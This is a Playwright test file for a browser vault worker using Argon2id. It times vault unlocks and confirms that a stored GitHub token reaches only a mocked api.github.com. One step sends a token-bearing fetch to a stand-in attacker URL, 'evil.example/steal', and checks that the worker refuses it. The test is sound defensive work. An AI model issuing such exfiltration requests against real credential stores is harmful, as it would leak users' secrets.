import { expect, test, type Page } from "@playwright/test";
import { build } from "vite";
import { fileURLToPath } from "node:url";

/**
 * P6C-03 in a real browser: the Vault worker with the real Argon2id (hash-wasm) at the shipped cost
 * (m = 64 MiB, t = 3, p = 1), driven over its message protocol.
 *
 * The app has no vault UI yet (P6C-04), so nothing in the built site imports the worker. This spec bundles
 * the worker's own source with Vite into one classic-free module script and serves it from the app's origin
 * (page.route), so the code under test is the same code the app will ship. It checks that:
 *  - the real KDF works in a worker (WASM loads, no network) and reports unlock timing for Chromium and Pixel;
 *  - the token goes only to api.github.com (the mocked GitHub), never into any reply the page receives;
 *  - a request to any other origin is refused and never leaves the worker.
 * Timings are logged and gated by a generous ceiling. Emulated profiles run on this machine's CPU, so a
 * real phone is slower: the plan's fallback (m = 46 MiB, t = 1) applies if a real device exceeds ~2 s.
 */

const WORKER_URL = "/JSPro/__test__/vault.worker.js";
const TOKEN = "ghp_E2EVAULTSECRET1234567890abcdef";
const PASSWORD = "correct horse battery staple";
/** Ceiling for one derivation on this CI machine. The measured value is printed, this only catches a hang. */
const KDF_CEILING_MS = 8_000;

let workerSource: string;

test.beforeAll(async () => {
  const entry = fileURLToPath(new URL("../../src/services/vault/vault.worker.ts", import.meta.url));
  const result = await build({
    configFile: false,
    logLevel: "silent",
    build: {
      write: false,
      minify: true,
      target: "es2022",
      lib: { entry, formats: ["es"], fileName: "vault.worker" },
      rolldownOptions: { output: { codeSplitting: false } },
    },
  });
  const outputs = (Array.isArray(result) ? result : [result]).flatMap((r) => ("output" in r ? r.output : []));
  const chunks = outputs.filter((o) => o.type === "chunk");
  expect(chunks).toHaveLength(1); // hash-wasm (WASM inlined) is part of the worker bundle in this harness
  workerSource = (chunks[0] as { code: string }).code;
});

async function openHarness(page: Page) {
  await page.route(`**${WORKER_URL}`, (route) => route.fulfill({ contentType: "text/javascript", body: workerSource }));
  const cors = { "access-control-allow-origin": "*", "access-control-allow-headers": "*", "access-control-expose-headers": "*" };
  const githubRequests: { url: string; method: string; authorization: string | undefined; accept: string | undefined }[] = [];
  const foreign: string[] = [];
  await page.route("https://api.github.com/**", async (route) => {
    const r = route.request();
    if (r.method() === "OPTIONS") return route.fulfill({ status: 204, headers: cors });
    githubRequests.push({ url: r.url(), method: r.method(), authorization: r.headers().authorization, accept: r.headers().accept });
    await route.fulfill({
      status: 200,
      contentType: "application/json",
      headers: { ...cors, "x-ratelimit-remaining": "4999", "x-ratelimit-reset": "1893456000", "x-secret-extra": "nope" },
      body: JSON.stringify({ login: "octocat" }),
    });
  });
  await page.route("https://evil.example/**", (route) => {
    foreign.push(route.request().url());
    return route.abort();
  });
  await page.goto("./");
  return { githubRequests, foreign };
}

/** Runs the worker in the page and returns every reply it posted, plus timings. */
async function drive(page: Page) {
  return page.evaluate(
    async ({ workerUrl, token, password }) => {
      const worker = new Worker(workerUrl, { type: "module" });
      const replies: unknown[] = [];
      let n = 0;
      const send = (message: Record<string, unknown>) =>
        new Promise<Record<string, unknown>>((resolve, reject) => {
          const id = `e${++n}`;
          const onMessage = (e: MessageEvent) => {
            if (e.data.id !== id) return;
            worker.removeEventListener("message", onMessage);
            replies.push(e.data);
            resolve(e.data);
          };
          worker.addEventListener("message", onMessage);
          worker.addEventListener("error", (e) => reject(new Error(e.message)), { once: true });
          worker.postMessage({ ...message, id });
        });
      const timed = async (message: Record<string, unknown>) => {
        const t0 = performance.now();
        const reply = await send(message);
        return { reply, ms: Math.round(performance.now() - t0) };
      };

      await send({ type: "init", image: null });
      const created = await timed({ type: "create", password });
      const image1 = created.reply.image as { header: Uint8Array; manifest: Uint8Array; items: unknown[] };
      const added = await timed({ type: "add", label: "GitHub", kind: "github-token", allowedOrigin: "https://api.github.com", secret: token });
      const itemId = ((added.reply.snapshot as { items: { id: string }[] }).items[0] as { id: string }).id;
      const image2 = added.reply.image;

      const fetched = await timed({ type: "fetchWith", itemId, url: "https://api.github.com/user", method: "GET", headers: { Accept: "application/vnd.github+json" } });
      const refused = await timed({ type: "fetchWith", itemId, url: "https://evil.example/steal", method: "GET" });

      // A second worker = a "reload": unlock from the stored ciphertext with the real KDF.
      worker.terminate();
      const second = new Worker(workerUrl, { type: "module" });
      const unlockTimes: number[] = [];
      let wrongCode = "";
      const send2 = (message: Record<string, unknown>) =>
        new Promise<Record<string, unknown>>((resolve) => {
          const id = `u${++n}`;
          const onMessage = (e: MessageEvent) => {
            if (e.data.id !== id) return;
            second.removeEventListener("message", onMessage);
            replies.push(e.data);
            resolve(e.data);
          };
          second.addEventListener("message", onMessage);
          second.postMessage({ ...message, id });
        });
      await send2({ type: "init", image: image2 });
      const t0 = performance.now();
      const wrong = await send2({ type: "unlock", password: "not the right password!" });
      unlockTimes.push(Math.round(performance.now() - t0));
      wrongCode = String(wrong.code);
      const t1 = performance.now();
      const ok = await send2({ type: "unlock", password });
      unlockTimes.push(Math.round(performance.now() - t1));
      second.terminate();

      return {
        createMs: created.ms,
        unlockMs: unlockTimes[1],
        wrongUnlockMs: unlockTimes[0],
        wrongCode,
        unlockedStatus: ((ok.snapshot as { status: string }) ?? { status: "?" }).status,
        fetchedStatus: fetched.reply.status,
        fetchedType: fetched.reply.type,
        fetchedBody: fetched.reply.body,
        fetchedHeaders: fetched.reply.headers,
        refusedCode: refused.reply.code,
        headerBytes: image1.header.length,
        replyJson: JSON.stringify(replies, (_k, v) => (v instanceof Uint8Array ? Array.from(v) : v)),
        replyBytesHaveToken: replies.some((r) => JSON.stringify(r, (_k, v) => (v instanceof Uint8Array ? new TextDecoder().decode(v) : v)).includes(token)),
      };
    },
    { workerUrl: WORKER_URL, token: TOKEN, password: PASSWORD },
  );
}

test("real Argon2id in the Vault worker: timings, token only to api.github.com, other origins refused", async ({ page }, testInfo) => {
  test.setTimeout(120_000);
  const { githubRequests, foreign } = await openHarness(page);
  const result = await drive(page);

  // Timing, reported per profile (carry-in 5).
  console.log(
    `[vault-argon2] ${testInfo.project.name}: create ${result.createMs} ms, unlock ${result.unlockMs} ms, ` +
      `wrong-password unlock ${result.wrongUnlockMs} ms (m=64 MiB, t=3, p=1)`,
  );
  testInfo.annotations.push({ type: "argon2-unlock-ms", description: String(result.unlockMs) });
  expect(result.createMs).toBeLessThan(KDF_CEILING_MS);
  expect(result.unlockMs).toBeLessThan(KDF_CEILING_MS);

  // Behaviour with the real KDF.
  expect(result.wrongCode).toBe("wrong-password");
  expect(result.unlockedStatus).toBe("unlocked");

  // The token went to api.github.com, in the Authorization header, and nowhere else.
  expect(githubRequests).toHaveLength(1);
  expect(githubRequests[0]).toMatchObject({ url: "https://api.github.com/user", method: "GET", authorization: `Bearer ${TOKEN}`, accept: "application/vnd.github+json" });
  expect(foreign).toEqual([]); // the refused request never reached the network
  expect(result.refusedCode).toBe("origin-refused");

  // The page only ever saw allow-listed response data.
  expect(result.fetchedType).toBe("fetched");
  expect(result.fetchedStatus).toBe(200);
  expect(result.fetchedBody).toBe('{"login":"octocat"}');
  expect(result.fetchedHeaders).toEqual({
    contentType: "application/json",
    link: null,
    rateLimitLimit: null,
    rateLimitRemaining: "4999",
    rateLimitReset: "1893456000",
  });
  expect(result.replyBytesHaveToken).toBe(false);
  expect(result.replyJson).not.toContain(TOKEN);
  expect(result.replyJson).not.toContain("Bearer");
});
